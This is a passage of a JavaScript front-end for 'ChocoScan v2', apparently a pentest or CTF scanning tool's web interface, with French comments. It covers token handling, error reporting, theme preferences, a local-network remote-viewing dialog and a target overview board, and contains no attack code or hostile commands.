// ChocoScan v2 — interface web (JS natif, aucune dépendance)
"use strict";

// ── Jeton (passé dans l'URL #t=..., jamais envoyé au serveur par le navigateur) ──
const m = location.hash.match(/t=([\w-]+)/);
if (m) { sessionStorage.setItem("chocotoken", m[1]); history.replaceState(null, "", "/"); }
const TOKEN = sessionStorage.getItem("chocotoken") || "";

const $ = (s) => document.querySelector(s);
const ANSI = /\x1b\[[0-9;?]*[A-Za-z]|\x1b\][^\x07]*\x07|\r(?!\n)/g;

// Petit créateur d'éléments. Tout texte passe par textContent : une sortie
// d'outil contenant du HTML ne sera jamais interprétée.
function h(tag, attrs = {}, ...children) {
  const el = document.createElement(tag);
  for (const [k, v] of Object.entries(attrs)) {
    if (k.startsWith("on")) el.addEventListener(k.slice(2), v);
    else if (k === "class") el.className = v;
    else if (v !== false && v != null) el.setAttribute(k, v === true ? "" : v);
  }
  for (const c of children.flat()) if (c != null) el.append(c instanceof Node ? c : String(c));
  return el;
}

// ── Repli et menu « ⋯ » ───────────────────────────────────────────────────────
// Un onglet est redessiné en entier : l'état ouvert/fermé est gardé ici, et retenu d'une visite à l'autre
// pour les panneaux (pas pour une piste ou un résultat, propres à une cible).
const FOLDS = { saved: JSON.parse(localStorage.getItem("chocofolds") || "{}"), session: {} };

/** Bloc replié. `build` n'est appelé qu'à l'ouverture : fermé, il ne coûte ni requête ni rendu. */
function fold(key, summary, build, { open = false, cls = "", session = false } = {}) {
  const store = session ? FOLDS.session : FOLDS.saved;
  const head = h("summary", {}, summary);
  const box = h("details", { class: `fold ${cls}`.trim(), open: store[key] ?? open }, head);
  const fill = () => { if (box.open && box.lastChild === head) box.append(...[build()].flat().filter(Boolean)); };
  head.addEventListener("click", () => {
    store[key] = !box.open;                       // le clic précède le changement d'état
    if (!session) localStorage.setItem("chocofolds", JSON.stringify(FOLDS.saved));
  });
  box.addEventListener("toggle", fill);
  fill();
  return box;
}

/** Panneau secondaire replié : son titre et ce qu'on y fait restent visibles. */
const foldPanel = (key, title, about, build, open = false) =>
  fold(key, [h("strong", {}, title), h("span", { class: "muted small" }, about)], build, { open, cls: "panel" });

/** Aide longue, repliée derrière son titre. */
const foldHint = (key, title, text) => fold(`aide-${key}`, title, () => h("p", {}, text), { cls: "hint" });

/** Menu flottant ouvert par `btn` ; `items` : boutons déjà prêts. Échap ou un clic ailleurs le ferme. */
function openMenu(btn, items) {
  const menu = h("div", { class: "menu", popover: "auto", role: "menu" }, items);
  items.forEach((x) => x.setAttribute("role", "menuitem"));
  menu.addEventListener("click", () => menu.hidePopover());
  menu.addEventListener("toggle", (e) => {
    btn.setAttribute("aria-expanded", String(e.newState === "open"));
    if (e.newState === "closed") menu.remove();
  });
  menu.addEventListener("keydown", (e) => {
    const step = { ArrowDown: 1, ArrowUp: -1 }[e.key];
    if (!step) return;
    e.preventDefault();
    items[(items.indexOf(document.activeElement) + step + items.length) % items.length].focus();
  });
  document.body.append(menu);
  menu.showPopover();
  const at = btn.getBoundingClientRect(), size = menu.getBoundingClientRect();
  menu.style.left = `${Math.max(8, Math.min(at.left, innerWidth - size.width - 8))}px`;
  menu.style.top = `${at.bottom + size.height + 8 > innerHeight ? Math.max(8, at.top - size.height - 4) : at.bottom + 4}px`;
  items[0].focus();
}

async function api(path, opts = {}) {
  const res = await fetch(path, {
    ...opts,
    headers: { "Content-Type": "application/json", "X-Token": TOKEN, ...(opts.headers || {}) },
    body: opts.body && typeof opts.body !== "string" && !(opts.body instanceof Blob) ? JSON.stringify(opts.body) : opts.body,
  });
  const type = res.headers.get("content-type") || "";
  const data = type.includes("json") ? await res.json() : await res.text();
  if (!res.ok) throw new Error((data && data.detail) || data || res.statusText);
  return data;
}

function toast(msg, bad = false) {
  const t = $("#toast");
  t.textContent = msg; t.className = bad ? "show bad" : "show";
  clearTimeout(toast._t); toast._t = setTimeout(() => (t.className = ""), 3500);
}

function triggerBlobDownload(blob, filename) {
  const url = URL.createObjectURL(blob);
  const a = h("a", { href: url, download: filename });
  document.body.append(a);
  a.click();
  a.remove();
  setTimeout(() => URL.revokeObjectURL(url), 10000);
}

// ── Erreurs JS non rattrapées : visibles sans F12, et remontées au serveur ────
// (terminal du serveur + ~/.chocoscan/logs/interface.log). Un bouton qui plante
// ne casse plus en silence.
const JSERR = { seen: new Set(), sent: 0 };
function reportError(kind, message, source = "", line = null, col = null, stack = "") {
  message = String(message || "").slice(0, 2000);
  // Extensions du navigateur, scripts d'autres origines (« Script error. ») et bruit connu : pas de nous
  if (source && !source.startsWith(location.origin)) return;
  if (/^Script error\.?$|ResizeObserver loop/.test(message)) return;
  const key = `${kind}|${message}|${source}|${line}`;
  if (JSERR.seen.has(key)) return;              // la même erreur en boucle : une seule fois
  JSERR.seen.add(key);
  toast(`Erreur de l'interface : ${message.split("\n")[0].slice(0, 160)} (détails dans le terminal du serveur)`, true);
  if (JSERR.sent >= 20) return;                  // une page qui part en vrille ne noie pas le serveur
  JSERR.sent++;
  // fetch direct, pas api() : une erreur du signalement ne doit pas se signaler elle-même
  fetch("/api/client-errors", { method: "POST", headers: { "Content-Type": "application/json", "X-Token": TOKEN },
    body: JSON.stringify({ kind, message, source: source.replace(location.origin, ""), line, col,
      stack: String(stack || "").slice(0, 2000), page: location.pathname + where() }) })
    .catch(() => {});
}
// Où en était l'utilisateur (S n'existe pas encore si l'erreur arrive au chargement)
function where() { try { return S.ws ? ` (cible ${S.ws}, onglet ${S.phase})` : ""; } catch { return ""; } }
window.addEventListener("error", (e) => {
  if (!(e instanceof ErrorEvent)) return;        // image ou script qui ne charge pas : pas une erreur JS
  reportError("error", e.message, e.filename || "", e.lineno || null, e.colno || null, e.error && e.error.stack);
});
window.addEventListener("unhandledrejection", (e) => {
  const r = e.reason;
  reportError("promise", r instanceof Error ? r.message : String(r), "", null, null, r instanceof Error ? r.stack : "");
});

// Transforme CVE-xxxx et EDB-xxxx en liens cliquables (sans jamais interpréter de HTML)
const LINK_RE = /\b(CVE-\d{4}-\d{4,7})\b|\bEDB-(?:ID[: ]*)?(\d{3,6})\b/gi;
function linkify(text) {
  const frag = document.createDocumentFragment();
  let last = 0;
  for (const m of text.matchAll(LINK_RE)) {
    frag.append(text.slice(last, m.index));
    const href = m[1] ? `https://nvd.nist.gov/vuln/detail/${m[1].toUpperCase()}` : `https://www.exploit-db.com/exploits/${m[2]}`;
    frag.append(h("a", { href, target: "_blank", rel: "noreferrer", class: "xref" }, m[0]));
    last = m.index + m[0].length;
  }
  frag.append(text.slice(last));
  return frag;
}

// Presse-papiers : navigator.clipboard n'existe pas hors HTTPS / localhost (« Suivre ailleurs »
// depuis un téléphone en http://192.168…) et peut être refusé : on retombe sur execCommand.
function copyText(text, done = "Copié") {
  const fallback = () => {
    const ta = h("textarea", { readonly: true, style: "position:fixed;top:0;left:0;opacity:0" });
    ta.value = text;
    (document.querySelector("dialog[open]") || document.body).append(ta);   // dans la fenêtre ouverte, sinon pas sélectionnable
    ta.select();
    let ok = false;
    try { ok = document.execCommand("copy"); } catch { ok = false; }
    ta.remove();
    if (ok) toast(done);
    else toast("Copie refusée par le navigateur : sélectionne le texte et fais Ctrl+C", true);
  };
  if (navigator.clipboard && window.isSecureContext)
    return navigator.clipboard.writeText(text).then(() => toast(done), fallback);
  fallback();
  return Promise.resolve();
}
const copy = (text) => copyText(text);

// ── État ──────────────────────────────────────────────────────────────────────
const S = { reg: null, ws: null, state: null, jobs: [], phase: "dashboard", job: null, lhost: "", runs: [], docs: [] };
const SPECIAL = new Set(["dashboard", "creds", "notes", "journal", "workspace"]);

// ── Workspaces ────────────────────────────────────────────────────────────────
async function loadWorkspaces(select) {
  const list = await api("/api/workspaces");
  const sel = $("#ws-select");
  sel.replaceChildren(...list.map((n) => h("option", { value: n }, n)));
  if (!list.length) { $("#app").hidden = true; $("#empty").hidden = false; return; }
  $("#empty").hidden = true; $("#app").hidden = false;
  const name = select || localStorage.getItem("chocows") || list[0];
  sel.value = list.includes(name) ? name : list[0];
  await openWorkspace(sel.value);
}

async function openWorkspace(name) {
  S.ws = name; localStorage.setItem("chocows", name); S.osintDefaults = null;   // valeurs OSINT de la cible précédente
  S.job = null; consoleReset(); $("#console").textContent = ""; $("#flt-count").textContent = ""; $("#console-title").textContent = "Sélectionne un job";
  $("#stdin-form").hidden = true; $("#shell-tools").hidden = true; $("#console-stop").hidden = true;
  if ($("#pty-direct")) $("#pty-direct").checked = false;
  $("#console").classList.remove("pty-direct");
  if ($("#flag-banner")) { $("#flag-banner").hidden = true; $("#flag-banner").replaceChildren(); }
  R.source = ""; R.status.clear(); R.q = "";
  PV.map = null; J.preview = null; J.edit = null;
  for (const url of capCache.values()) URL.revokeObjectURL(url);
  capCache.clear();
  SH.list = []; SH.active = ""; SH.alive = 0; $("#shells").hidden = true;
  // Rien de l'ancienne cible ne reste à l'écran : un clic pendant le chargement l'écrirait dans la nouvelle
  S.state = null; S.jobs = []; S.runs = []; DRAFT.pending = []; DRAFT.focus = null;
  for (const id of ["#tabs", "#phase-actions", "#tool-grid", "#tool-more", "#extra", "#mode-switch"]) $(id).replaceChildren();
  $("#hosts-chip").hidden = true;
  renderJobs(); renderRun();
  setLoading(true);
  $("#ws-info").textContent = "Chargement…";
  try {
    await Promise.all([refreshState(), refreshJobs(), refreshRuns()]);
    await refreshShells();
  } catch (e) {
    if (S.ws !== name) return;                   // une autre cible a été choisie entre-temps
    if (!S.state) $("#ws-info").textContent = "Chargement impossible : choisis une autre cible ou recharge la page";
    toast(e.message, true);
  }
}

// Les boutons qui lisent la fiche attendent qu'elle soit là
function setLoading(on) {
  for (const id of ["#app", "#sessions-btn", "#repeater-btn", "#quest-toggle", "#ai-toggle"]) $(id).inert = on;
}

async function refreshRuns() {
  const ws = S.ws;
  const runs = await api(`/api/workspaces/${ws}/playbooks`);
  if (S.ws !== ws) return;
  S.runs = runs;
  renderRun();
}

// La fiche de la cible. On dit au serveur quels résultats on a déjà : il n'envoie que les nouveaux.
async function fetchState(ws) {
  const had = S.state;
  const st = await api(`/api/workspaces/${ws}${had ? `?connus=${had.findings_tag}` : ""}`);
  if (st.findings_from) st.findings = had.findings.slice(0, st.findings_from).concat(st.findings);
  delete st.findings_from;
  return st;
}

// keep : rafraîchissement venu du serveur (job fini, reconnexion), la saisie en cours est gardée
let stateSeq = 0, stateShown = 0;
async function refreshState({ keep = false } = {}) {
  const ws = S.ws, seq = ++stateSeq;
  const fresh = await fetchState(ws);
  if (S.ws !== ws) return;                       // réponse en retard : la cible a changé
  if (seq > stateShown || !S.state) { S.state = fresh; stateShown = seq; }
  const st = S.state;
  setLoading(false);
  renderModeSwitch(); renderAiToggle(); renderQuestToggle();
  $("#ws-info").textContent = `${st.target}${st.domain ? " · " + st.domain : ""} · ${st.services.length} services · ${st.findings.length} résultats`;
  const chip = $("#hosts-chip");
  chip.hidden = !(st.domain_hint && !st.domain) && !st.hosts_missing && !st.scope_missing;
  chip.textContent = st.domain_hint && !st.domain ? `Domaine détecté : ${st.domain_hint}`
    : st.hosts_missing ? `/etc/hosts : ${st.hosts_missing} nom(s) à ajouter` : `${st.scope_missing} nom(s) hors scope`;
  render({ keep });
}

// ── Personnalisation de l'interface (voir theme.js) ───────────────────────────
function prefsDialog() {
  let state = ChocoUI.load();
  const [minSize, maxSize] = ChocoUI.LIMITS.fontSize;
  const [minRad, maxRad] = ChocoUI.LIMITS.radius;

  const codes = h("span", { class: "prefs-codes" });
  const contrastEl = h("span", { class: "prefs-contrast" });
  const swatch = h("div", { class: "prefs-swatch", "aria-hidden": "true" }, "Aa");

  const picker = h("input", {
    type: "color",
    id: "pref-color-picker",
    class: "prefs-picker",
    title: "Pipette couleur d'accent",
    "aria-label": "Pipette couleur d'accent",
  });
  const colorText = h("input", {
    type: "text",
    id: "pref-color-text",
    autocomplete: "off",
    spellcheck: "false",
    placeholder: "255 255 0 · 255, 255, 0 · rgb(255, 255, 0) · #ffff00",
    "aria-label": "Couleur d'accent en saisie libre (RGB ou hexadécimal)",
  });

  const channels = {};
  const chDefs = [
    ["r", "R", "Rouge"],
    ["g", "G", "Vert"],
    ["b", "B", "Bleu"],
  ];

  const fontSelect = h("select", { id: "pref-font", "aria-label": "Police d'écriture" },
    ChocoUI.FONTS.map((f) => h("option", { value: f.id }, f.label)));
  const fontHelp = h("span", { class: "muted small" });

  const sizeVal = h("span", { class: "prefs-val" });
  const sizeRange = h("input", {
    type: "range",
    id: "pref-font-size",
    min: String(minSize),
    max: String(maxSize),
    step: "1",
    "aria-label": "Taille du texte",
  });

  const radiusVal = h("span", { class: "prefs-val" });
  const radiusRange = h("input", {
    type: "range",
    id: "pref-radius",
    min: String(minRad),
    max: String(maxRad),
    step: "1",
    "aria-label": "Arrondi des bordures",
  });

  const styleCards = ChocoUI.STYLES.map((st) => {
    const p = st.preset;
    const ci = ChocoUI.contrastInfo(p.r, p.g, p.b);
    const check = h("span", { class: "style-check", hidden: true }, "✓");
    const btn = h("button", {
      type: "button",
      class: "style-card",
      "data-style": st.id,
      "data-style-pick": st.id,
      title: st.desc,
      onclick: () => {
        state = ChocoUI.presetFor(st.id, state.fontSize);
        commit("style");
      },
    },
      h("div", { class: "style-dots", "aria-hidden": "true" },
        h("span", { class: "style-dot style-dot-accent" }),
        h("span", { class: "style-dot style-dot-ok" }),
        h("span", { class: "style-dot style-dot-warn" }),
        h("span", { class: "style-dot style-dot-run" })),
      h("div", { class: "style-card-box" },
        h("strong", {}, st.label),
        h("span", {}, st.desc)),
      h("div", { class: "style-card-bar", "aria-hidden": "true" },
        h("span", { class: "style-card-btn" }, "Lancer"),
        h("code", { class: "style-card-term" }, "80/tcp")),
      check);
    btn.style.setProperty("--accent-r", String(p.r));
    btn.style.setProperty("--accent-g", String(p.g));
    btn.style.setProperty("--accent-b", String(p.b));
    btn.style.setProperty("--accent-contrast", ci.color);
    btn.style.setProperty("--radius", `${p.radius}px`);
    return { id: st.id, btn, check };
  });

  function sync(source) {
    const hex = ChocoUI.rgbToHex(state.r, state.g, state.b);
    const ci = ChocoUI.contrastInfo(state.r, state.g, state.b);
    for (const sc of styleCards) {
      const on = sc.id === state.style;
      sc.btn.classList.toggle("active", on);
      sc.check.hidden = !on;
    }
    codes.textContent = `rgb(${state.r}, ${state.g}, ${state.b}) · ${hex}`;
    contrastEl.textContent = `Contraste auto : ${ci.color} (${ci.ratio.toFixed(1)}:1)`;
    if (source !== "picker") picker.value = hex;
    if (source !== "text") {
      colorText.value = `${state.r} ${state.g} ${state.b}`;
      colorText.classList.remove("bad");
    }
    for (const [key] of chDefs) {
      if (source !== `range-${key}`) channels[key].range.value = String(state[key]);
      if (source !== `num-${key}`) channels[key].num.value = String(state[key]);
    }
    fontSelect.value = state.font;
    const fObj = ChocoUI.FONTS.find((f) => f.id === state.font);
    fontHelp.textContent = fObj ? fObj.help : "";
    sizeRange.value = String(state.fontSize);
    sizeVal.textContent = `${state.fontSize}px`;
    radiusRange.value = String(state.radius);
    radiusVal.textContent = `${state.radius}px`;
  }

  function commit(source) {
    state = ChocoUI.save(state);
    sync(source);
  }

  const onPicker = () => {
    const parsed = ChocoUI.parseColor(picker.value);
    if (!parsed) return;
    state = { ...state, ...parsed };
    commit("picker");
  };
  picker.addEventListener("input", onPicker);
  picker.addEventListener("change", onPicker);

  colorText.addEventListener("input", () => {
    const raw = colorText.value.trim();
    if (!raw) { colorText.classList.remove("bad"); return; }
    const parsed = ChocoUI.parseColor(raw);
    if (parsed) {
      colorText.classList.remove("bad");
      state = { ...state, ...parsed };
      commit("text");
    }
  });
  const normalizeText = () => {
    const parsed = ChocoUI.parseColor(colorText.value);
    if (parsed) {
      state = { ...state, ...parsed };
      commit("normalize");
    } else {
      sync("normalize");
    }
  };
  colorText.addEventListener("blur", normalizeText);
  colorText.addEventListener("keydown", (e) => {
    if (e.key === "Enter") { e.preventDefault(); normalizeText(); }
  });

  const chRows = chDefs.map(([key, short, label]) => {
    const range = h("input", {
      type: "range",
      id: `pref-${key}-range`,
      min: "0",
      max: "255",
      step: "1",
      "aria-label": `Canal ${label} (curseur)`,
    });
    const num = h("input", {
      type: "number",
      id: `pref-${key}-num`,
      min: "0",
      max: "255",
      step: "1",
      inputmode: "numeric",
      "aria-label": `Canal ${label} (0 à 255)`,
    });
    range.addEventListener("input", () => {
      state = { ...state, [key]: ChocoUI.clamp(range.value, 0, 255, state[key]) };
      commit(`range-${key}`);
    });
    num.addEventListener("input", () => {
      if (num.value.trim() === "") return;
      state = { ...state, [key]: ChocoUI.clamp(num.value, 0, 255, state[key]) };
      commit(`num-${key}`);
    });
    const normalizeNum = () => {
      if (num.value.trim() !== "") {
        state = { ...state, [key]: ChocoUI.clamp(num.value, 0, 255, state[key]) };
        commit("normalize");
      } else {
        num.value = String(state[key]);
      }
    };
    num.addEventListener("blur", normalizeNum);
    num.addEventListener("change", normalizeNum);
    channels[key] = { range, num };
    return h("div", { class: `prefs-ch prefs-ch-${key}` },
      h("span", { class: "prefs-ch-lbl", title: label }, short),
      range,
      num);
  });

  fontSelect.addEventListener("change", () => {
    state = { ...state, font: fontSelect.value };
    commit("font");
  });
  sizeRange.addEventListener("input", () => {
    state = { ...state, fontSize: ChocoUI.clamp(sizeRange.value, minSize, maxSize, state.fontSize) };
    commit("fontSize");
  });
  radiusRange.addEventListener("input", () => {
    state = { ...state, radius: ChocoUI.clamp(radiusRange.value, minRad, maxRad, state.radius) };
    commit("radius");
  });

  const resetBtn = h("button", {
    type: "button",
    id: "pref-reset",
    class: "ghost",
    onclick: () => {
      state = ChocoUI.reset();
      sync("reset");
      toast("Préférences réinitialisées");
    },
  }, "Réinitialiser");

  $("#prefs-body").replaceChildren(
    h("div", { class: "prefs-wrap" },
      h("section", { class: "prefs-sec" },
        h("div", { class: "prefs-sec-head" },
          h("h4", {}, "Thème de l'interface"),
          h("span", { class: "muted small" }, "Ambiance visuelle (personnalisable librement ci-dessous)")),
        h("div", { class: "style-grid" }, styleCards.map((sc) => sc.btn))),

      h("div", { class: "prefs-preview" },
        h("div", { class: "prefs-swatch-wrap" },
          swatch,
          h("div", { class: "prefs-meta" }, codes, contrastEl)),
        h("div", { class: "prefs-demo", "aria-hidden": "true" },
          h("span", { class: "prefs-demo-btn" }, "Lancer"),
          h("span", { class: "prefs-demo-chip" }, "Actif"),
          h("span", { class: "prefs-demo-link" }, "Lien"),
          h("span", { class: "prefs-demo-bar" }, h("span")))),

      h("section", { class: "prefs-sec" },
        h("div", { class: "prefs-sec-head" },
          h("h4", {}, "Couleur d'accent (RGB 0–255)"),
          h("span", { class: "muted small" }, "Boutons, focus, liens, badges, barres et surlignages")),
        h("div", { class: "prefs-color-top" },
          picker,
          h("div", { class: "prefs-text-wrap" },
            colorText,
            h("span", { class: "muted small" }, "Formats acceptés : 255 255 0 · 255, 255, 0 · rgb(255, 255, 0) · #ffff00 · #ff0"))),
        h("div", { class: "prefs-channels" }, chRows)),

      h("section", { class: "prefs-sec" },
        h("div", { class: "prefs-sec-head" },
          h("h4", {}, "Typographie et géométrie"),
          h("span", { class: "muted small" }, "Police, taille globale et arrondis de l'interface")),
        h("div", { class: "prefs-field" },
          h("div", { class: "prefs-field-head" }, h("span", {}, "Police d'écriture")),
          fontSelect,
          fontHelp),
        h("div", { class: "prefs-grid" },
          h("div", { class: "prefs-field" },
            h("div", { class: "prefs-field-head" }, h("span", {}, "Taille du texte"), sizeVal),
            sizeRange,
            h("div", { class: "prefs-scale" },
              h("span", {}, `${minSize}px`),
              h("span", {}, `${Math.round((minSize + maxSize) / 2)}px`),
              h("span", {}, `${maxSize}px`))),
          h("div", { class: "prefs-field" },
            h("div", { class: "prefs-field-head" }, h("span", {}, "Arrondi des bordures"), radiusVal),
            radiusRange,
            h("div", { class: "prefs-scale" },
              h("span", {}, `${minRad}px`),
              h("span", {}, `${Math.round((minRad + maxRad) / 2)}px`),
              h("span", {}, `${maxRad}px`))))),

      h("div", { class: "prefs-foot" },
        h("span", { class: "muted small" }, "Sauvegardé automatiquement dans ce navigateur. La console reste sombre pour les couleurs ANSI."),
        resetBtn)));

  sync("init");
  if (!$("#dlg-prefs").open) $("#dlg-prefs").showModal();
}

// ── Suivi du scan depuis un autre appareil (réseau local) ─────────────────────
const REMOTE = { data: null, idx: 0 };

function updateRemoteBtn(st) {
  const btn = $("#remote-btn");
  if (!btn || !st) return;
  if (st.is_remote_client) {
    btn.hidden = true;
    return;
  }
  btn.hidden = false;
  btn.classList.toggle("remote-on", Boolean(st.active));
  btn.textContent = st.active ? "📱 Suivi actif" : "📱 Suivre ailleurs";
  btn.title = st.active
    ? `Accès réseau actif sur 0.0.0.0:${st.port} — cliquer pour afficher l'URL ou couper l'accès`
    : "Ouvrir un accès réseau temporaire pour suivre le scan depuis un téléphone ou un autre appareil";
}

async function refreshRemoteBtn() {
  try {
    REMOTE.data = await api("/api/remote");
    updateRemoteBtn(REMOTE.data);
  } catch (e) { /* silencieux au démarrage */ }
}

function renderRemoteDialog() {
  const st = REMOTE.data;
  const body = $("#remote-body");
  if (!st) {
    body.replaceChildren(h("p", { class: "muted" }, "Chargement…"));
    return;
  }
  updateRemoteBtn(st);

  if (st.is_remote_client) {
    body.replaceChildren(
      h("p", { class: "hint" }, "Tu consultes déjà ChocoScan depuis un autre appareil. Le partage réseau se pilote uniquement depuis la machine hôte."));
    return;
  }

  const roChk = h("input", { type: "checkbox", id: "remote-readonly" });
  roChk.checked = Boolean(st.read_only);
  roChk.onchange = async () => {
    if (!st.active) return;
    try {
      REMOTE.data = await api("/api/remote/start", { method: "POST", body: { read_only: roChk.checked } });
      renderRemoteDialog();
      toast(roChk.checked ? "Mode lecture seule activé" : "Contrôle complet activé");
    } catch (e) {
      roChk.checked = !roChk.checked;
      toast(e.message, true);
    }
  };

  if (!st.active) {
    const startBtn = h("button", {
      id: "remote-start-btn",
      onclick: async () => {
        startBtn.disabled = true;
        try {
          REMOTE.data = await api("/api/remote/start", { method: "POST", body: { read_only: roChk.checked } });
          REMOTE.idx = 0;
          renderRemoteDialog();
          toast(`Accès réseau ouvert sur le port ${REMOTE.data.port}`);
        } catch (e) {
          startBtn.disabled = false;
          toast(e.message, true);
        }
      },
    }, "▶ Activer le suivi sur un autre appareil");

    body.replaceChildren(
      h("div", { class: "remote-wrap" },
        h("div", { class: "remote-status" },
          h("span", { class: "remote-pill" }, h("span", { class: "dot" }), "Accès distant désactivé"),
          h("span", { class: "muted small" }, "Écoute uniquement sur 127.0.0.1")),
        h("p", { class: "muted small" },
          "Active un accès temporaire sur ton réseau local (0.0.0.0) partageant tes scans en direct, ta console et tes workspaces sans redémarrer ChocoScan."),
        h("label", { class: "chk opt" }, roChk, "Mode lecture seule (suivi du scan sans pouvoir lancer de commandes)"),
        h("div", { class: "remote-cmd" },
          h("code", {}, st.command),
          h("button", { class: "ghost small", onclick: () => copy(st.command) }, "Copier")),
        h("div", { class: "remote-actions" },
          h("span", { class: "muted small" }, "Utilise cet accès uniquement sur un réseau privé (Wi-Fi maison, Tailscale)."),
          startBtn)));
    return;
  }

  const urls = st.urls || [];
  if (REMOTE.idx >= urls.length) REMOTE.idx = 0;
  const cur = urls[REMOTE.idx] || null;

  const urlInput = cur ? h("input", {
    type: "text",
    id: "remote-url",
    readonly: true,
    value: cur.url,
    onclick: (e) => e.target.select(),
  }) : null;

  const qrEl = cur && cur.qr_svg
    ? h("div", { class: "remote-qr-box" },
      h("img", {
        class: "remote-qr",
        src: `data:image/svg+xml;charset=utf-8,${encodeURIComponent(cur.qr_svg)}`,
        alt: `QR code vers ${cur.url}`,
      }))
    : null;

  const ifaceBar = urls.length > 1
    ? h("div", { class: "remote-ifaces" }, urls.map((u, i) =>
      h("button", {
        type: "button",
        class: "chip" + (i === REMOTE.idx ? " on" : ""),
        onclick: () => { REMOTE.idx = i; renderRemoteDialog(); },
      }, `${u.label} · ${u.ip}`)))
    : null;

  const stopBtn = !st.already_exposed ? h("button", {
    id: "remote-stop-btn",
    class: "danger",
    onclick: async () => {
      stopBtn.disabled = true;
      try {
        REMOTE.data = await api("/api/remote/stop", { method: "POST" });
        renderRemoteDialog();
        toast("Accès distant coupé");
      } catch (e) {
        stopBtn.disabled = false;
        toast(e.message, true);
      }
    },
  }, "⏹ Couper l'accès distant") : null;

  body.replaceChildren(
    h("div", { class: "remote-wrap" },
      h("div", { class: "remote-status on" },
        h("span", { class: "remote-pill" }, h("span", { class: "dot" }), `Actif sur 0.0.0.0:${st.port}`),
        h("span", { class: "badge ok" }, st.already_exposed ? "Lancé avec --host 0.0.0.0" : (st.read_only ? "Lecture seule" : "Contrôle complet"))),
      cur ? h("div", { class: "remote-main" },
        qrEl,
        h("div", { class: "remote-info" },
          h("span", { class: "muted small" }, `Ouvre cette URL (ou scanne le QR code) depuis ton téléphone sur le même réseau (${cur.label}) :`),
          h("div", { class: "remote-url-row" },
            urlInput,
            h("button", { id: "remote-copy-btn", onclick: () => copy(cur.url) }, "Copier l'URL")),
          ifaceBar,
          !st.already_exposed
            ? h("label", { class: "chk opt" }, roChk, "Mode lecture seule (suivi du scan sans pouvoir lancer de commandes)")
            : null))
        : h("p", { class: "hint warn-hint" },
          `Aucune IP réseau locale détectée automatiquement. Utilise l'IP de cette machine sur le port ${st.port}.`),
      h("div", { class: "remote-cmd" },
        h("code", {}, st.command),
        h("button", { class: "ghost small", onclick: () => copy(st.command) }, "Copier")),
      h("p", { class: "hint warn-hint small" },
        "⚠ Protégé uniquement par le jeton temporaire (HTTP local). À utiliser sur un réseau privé de confiance (Wi-Fi maison, Tailscale) et à couper dès que tu as fini."),
      h("div", { class: "remote-actions" },
        h("span", { class: "muted small" }, "Les scans en cours et la console restent synchronisés en direct."),
        stopBtn)));
}

async function remoteDialog() {
  const dlg = $("#dlg-remote");
  $("#remote-body").replaceChildren(h("p", { class: "muted" }, "Activation de l'accès réseau local…"));
  if (!dlg.open) dlg.showModal();
  try {
    let st = await api("/api/remote");
    if (!st.active && !st.is_remote_client) {
      st = await api("/api/remote/start", { method: "POST", body: { read_only: false } });
      toast(`Accès réseau ouvert sur 0.0.0.0:${st.port}`);
    }
    REMOTE.data = st;
    REMOTE.idx = 0;
    renderRemoteDialog();
  } catch (e) {
    $("#remote-body").replaceChildren(
      h("p", { class: "error" }, `Impossible d'activer l'accès distant : ${e.message}`),
      h("button", { class: "ghost", onclick: remoteDialog }, "Réessayer"));
  }
}

// ── Vue d'ensemble : toutes les cibles sur une carte ──────────────────────────
const OV = { data: null, mode: "", q: "" };
const STAGE = { "nouvelle": ["Nouvelle", "st-new"], "énumération": ["Énumération", "st-enum"],
  "accès": ["Accès", "st-access"], "root": ["Root", "st-root"] };
const ago = (ts) => {
  if (!ts) return "aucune activité";
  const s = Date.now() / 1000 - ts;
  return s < 90 ? "à l'instant" : s < 3600 ? `il y a ${Math.round(s / 60)} min`
    : s < 86400 ? `il y a ${Math.round(s / 3600)} h` : `il y a ${Math.round(s / 86400)} j`;
};

async function overviewDialog() {
  const dlg = $("#dlg-overview");
  $("#ov-body").replaceChildren(h("p", { class: "muted" }, "Chargement…"));
  if (!dlg.open) dlg.showModal();
  try { OV.data = await api("/api/overview"); drawOverview(); }
  catch (e) { $("#ov-body").replaceChildren(h("p", { class: "error" }, e.message)); }
}

function ovCard(i) {
  if (i.error) return h("div", { class: "ov-card broken" }, h("strong", {}, i.name), h("span", { class: "muted small" }, i.error));
  const [slabel, scls] = STAGE[i.stage] || [i.stage, "st-new"];
  const c = i.counts;
  const stats = [c.ports ? `${c.ports} port(s)` : null, i.bounty ? `${i.bounty.subdomains} sous-domaine(s)` : null,
    c.findings ? `${c.findings} résultat(s)` : null,
    c.creds ? `${c.creds} identifiant(s)${c.creds_valid ? ` dont ${c.creds_valid} valide(s)` : ""}` : null].filter(Boolean).join(" · ");
  const badges = [
    i.flags.user ? h("span", { class: "badge ok" }, "🏁 user") : null,
    i.flags.root ? h("span", { class: "badge ok" }, "🏁 root") : null,
    c.high ? h("span", { class: "badge noisy" }, `${c.high} critique(s)`) : null,
    i.bounty && i.bounty.idor ? h("span", { class: "badge noisy" }, `${i.bounty.idor} IDOR`) : null,
    i.bounty && i.bounty.sent ? h("span", { class: "badge" }, `${i.bounty.sent} rapport(s)${i.bounty.paid ? ` · ${i.bounty.paid} €` : ""}`) : null,
    i.running ? h("span", { class: "badge run" }, `● ${i.running} job(s) en cours`) : null,
    i.ai.on ? h("span", { class: "badge mine", title: i.ai.objective || "Mode IA activé" },
      "🤖" + (i.ai.objective ? ` ${i.ai.objective}` : " IA") + (i.ai.steps ? ` · étape ${i.ai.steps}` : "")) : null,
  ].filter(Boolean);
  return h("button", { class: "ov-card" + (i.name === S.ws ? " current" : ""), title: "Ouvrir cette cible",
      onclick: async () => { $("#dlg-overview").close(); S.phase = "dashboard"; await loadWorkspaces(i.name); } },
    ...[h("div", { class: "ov-top" }, h("strong", {}, i.name), h("span", { class: `ov-stage ${scls}` }, slabel)),
      h("div", { class: "muted small ov-target" }, i.target + (i.domain && i.domain !== i.target ? ` · ${i.domain}` : "")),
      h("div", { class: "ov-phases", title: i.phases.map((p) => `${p.label} : ${p.status}`).join("\n") },
        i.phases.map((p) => h("span", { class: `ov-ph ${STATUS_CLASS[p.status] || "todo"}` }))),
      h("div", { class: "small" }, stats || h("span", { class: "muted" }, "Rien de lancé pour l'instant")),
      badges.length ? h("div", { class: "ov-badges" }, badges) : null,
      i.next ? h("div", { class: "small ov-next" }, `→ ${i.next}`) : null,
      h("div", { class: "muted small" }, ago(i.last))].filter(Boolean));
}

function ovSections() {
  const q = OV.q.toLowerCase();
  const items = OV.data.items.filter((i) => (!OV.mode || i.mode === OV.mode || (i.error && !OV.mode))
